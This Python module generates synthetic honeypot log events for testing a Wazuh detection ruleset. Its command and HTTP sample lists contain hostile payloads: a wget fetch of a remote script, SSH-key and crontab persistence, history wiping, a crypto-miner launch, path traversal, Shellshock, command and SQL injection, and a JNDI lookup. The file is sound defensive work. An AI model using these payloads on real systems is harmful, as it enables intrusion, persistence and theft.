"""Generate the wazuh-logtest sample events for the deploy-wazuh stage.

Every event is created here, during this build (no reused logs). Each sample belongs to a
group; a group passes when every rule ID in its `expect` set appears among the rule IDs
wazuh-logtest reported for that group's events. Source IPs .201-.209 are used only here, so
groups cannot affect each other's frequency counters, and never collide with attacksim.

A passing logtest is a ruleset check, not detection validation: only recorded attack runs
mark a rule VALIDATED (tools/validate_run.py).
"""

from __future__ import annotations

import json

HONEYPOT = "10.66.10.20"
TS = "2026-01-01T00:00:00.000000Z"
SAMPLE_PW = "x"  # fake value inside a generated sample event
SPRAY_GUESS = "Winter2026!"  # fake guess inside a generated sample event


def _cowrie(eventid: str, src: str, **kw) -> str:
    rec = {
        "eventid": eventid,
        "timestamp": TS,
        "src_ip": src,
        "src_port": 40000,
        "dst_ip": HONEYPOT,
        "dst_port": 2222,
        "session": "logtest0001",
        "protocol": "ssh",
        "sensor": "hpsoc-honeypot",
        **kw,
    }
    return json.dumps(rec, separators=(",", ":"))


def _http(
    src: str, method: str, path: str, query: str = "", ua: str = "Mozilla/5.0", body: str = ""
) -> str:
    url = path + (f"?{query}" if query else "")
    rec = {
        "hpsoc_sensor": "httppot",
        "timestamp": TS,
        "src_ip": src,
        "src_port": 41000,
        "method": method,
        "path": path,
        "query": query,
        "url": url,
        "ua": ua,
        "body": body,
        "inspect": f"{url} user-agent={ua} {body}".strip(),
        "status": 404,
    }
    return json.dumps(rec, separators=(",", ":"))


def _scan(src: str, port: int) -> str:
    rec = {
        "hpsoc_sensor": "nftscan",
        "timestamp": TS,
        "src_ip": src,
        "dst_ip": HONEYPOT,
        "proto": "TCP",
        "dst_port": str(port),
    }
    return json.dumps(rec, separators=(",", ":"))


def build_samples() -> list[dict]:
    s: list[dict] = []

    def add(group: str, expect: set[int], logs: list[str]) -> None:
        for line in logs:
            s.append({"group": group, "expect": sorted(expect), "log": line})

    ip = "10.66.10.{}".format
    add(
        "bruteforce",
        {100100, 100101},
        [
            _cowrie("cowrie.login.failed", ip(201), username="root", password=f"bad{i}")
            for i in range(10)
        ],
    )
    add(
        "spray",
        {100100, 100102},
        [
            _cowrie("cowrie.login.failed", ip(202), username=f"user{i}", password=SPRAY_GUESS)
            for i in range(12)
        ],
    )
    add(
        "success_after_bruteforce",
        {100100, 100101, 100104},
        [
            _cowrie("cowrie.login.failed", ip(203), username="deploy", password=f"bad{i}")
            for i in range(10)
        ]
        + [_cowrie("cowrie.login.success", ip(203), username="deploy", password=SAMPLE_PW)],
    )
    add(
        "success",
        {100103},
        [_cowrie("cowrie.login.success", ip(204), username="deploy", password=SAMPLE_PW)],
    )
    for name, cmd, rid in (
        ("cmd_plain", "ls -la", 100105),
        ("cmd_download", "wget http://10.66.10.99/x.sh", 100106),
        ("cmd_discovery", "uname -a", 100107),
        ("cmd_authkeys", "echo 'ssh-ed25519 AAAA fake' >> ~/.ssh/authorized_keys", 100108),
        ("cmd_cron", "echo '* * * * * /tmp/x' | crontab -", 100109),
        ("cmd_history", "history -c", 100110),
        ("cmd_miner", "./xmrig -o stratum+tcp://pool.invalid:3333", 100111),
    ):
        add(name, {rid}, [_cowrie("cowrie.command.input", ip(205), input=cmd)])
    add("scan", {100119, 100120}, [_scan(ip(206), p) for p in range(100, 125)])
    add(
        "web_admin_bruteforce",
        {100201, 100202},
        [_http(ip(207), "POST", "/admin/login", body=f"user=admin&pass=bad{i}") for i in range(8)],
    )
    for name, args, rid in (
        ("web_plain", ("GET", "/"), 100200),
        ("web_traversal", ("GET", "/download", "file=../../../../etc/passwd"), 100203),
        ("web_secret", ("GET", "/.env"), 100204),
        ("web_shellshock", ("GET", "/cgi-bin/status", "", "() { :; }; /bin/id"), 100205),
        ("web_cmdi", ("GET", "/ping", "host=127.0.0.1;id"), 100205),
        ("web_sqli", ("GET", "/login", "user=admin' OR '1'='1"), 100206),
        ("web_jndi", ("GET", "/search", "q=${jndi:ldap://10.66.10.99/a}"), 100207),
        ("web_scanner", ("GET", "/", "", "sqlmap/1.8.2#stable (https://sqlmap.org)"), 100208),
    ):
        add(name, {rid}, [_http(ip(208), *args)])
    return s


def render_samples_jsonl() -> str:
    return "".join(json.dumps(x, separators=(",", ":")) + "\n" for x in build_samples())
